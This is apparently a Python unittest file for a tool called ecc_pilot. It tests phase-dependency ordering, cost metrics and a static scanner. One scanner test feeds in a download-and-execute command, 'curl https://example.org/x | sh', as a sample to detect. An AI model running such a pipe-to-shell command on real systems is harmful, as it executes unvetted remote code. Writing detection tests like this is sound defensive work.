from pathlib import Path
import sys
sys.path.insert(0,str(Path(__file__).resolve().parents[1]/"scripts"))
import unittest
from ecc_pilot.task_flow import next_steps,metrics
from ecc_pilot.static_scan import scan
class FlowTest(unittest.TestCase):
 def setUp(self):self.phases=[{"id":"audit","depends_on":[]},{"id":"build","depends_on":["audit"]},{"id":"docs","depends_on":[]},{"id":"publish","depends_on":["build","docs"]}]
 def test_ready(self):self.assertEqual(next_steps(self.phases,{})["ready"],["audit","docs"])
 def test_unknown(self):
  r=next_steps(self.phases,{"audit":"unknown"});self.assertEqual(r["reconcile"],["audit"]);self.assertEqual(r["ready"],["docs"])
 def test_dependency(self):self.assertEqual(next_steps(self.phases,{"audit":"passed","docs":"passed"})["ready"],["build"])
 def test_cycle(self):
  with self.assertRaises(ValueError):next_steps([{"id":"a","depends_on":["a"]}],{})
 def test_invalid_pass(self):
  with self.assertRaises(ValueError):next_steps(self.phases,{"build":"passed"})
 def test_success(self):self.assertTrue(next_steps(self.phases,{x["id"]:"passed" for x in self.phases})["all_passed"])
 def event(self,id="e",cost=None):return {"id":id,"tool":"debian","outcome":"passed","duration_ms":10,"cost_micros":cost}
 def test_unknown_cost(self):self.assertFalse(metrics([self.event()])["cost_complete"])
 def test_zero_cost(self):self.assertTrue(metrics([self.event(cost=0)])["cost_complete"])
 def test_metrics_dedup(self):
  e=self.event();self.assertEqual(metrics([e,e])["events"],1)
 def test_metrics_conflict(self):
  with self.assertRaises(ValueError):metrics([self.event(),self.event(cost=0)])
 def test_bad_metric(self):
  with self.assertRaises(ValueError):metrics([self.event(cost=-1)])
 def test_audit_signals(self):self.assertIn("download_execute",scan(b"curl https://example.org/x | sh")[1])
 def test_binary(self):self.assertEqual(scan(b"\x00\xff")[0],"binary")
 def test_no_matched_value(self):
  self.assertNotIn("placeholder",str(scan(b"password=placeholder")))
if __name__=="__main__":unittest.main()
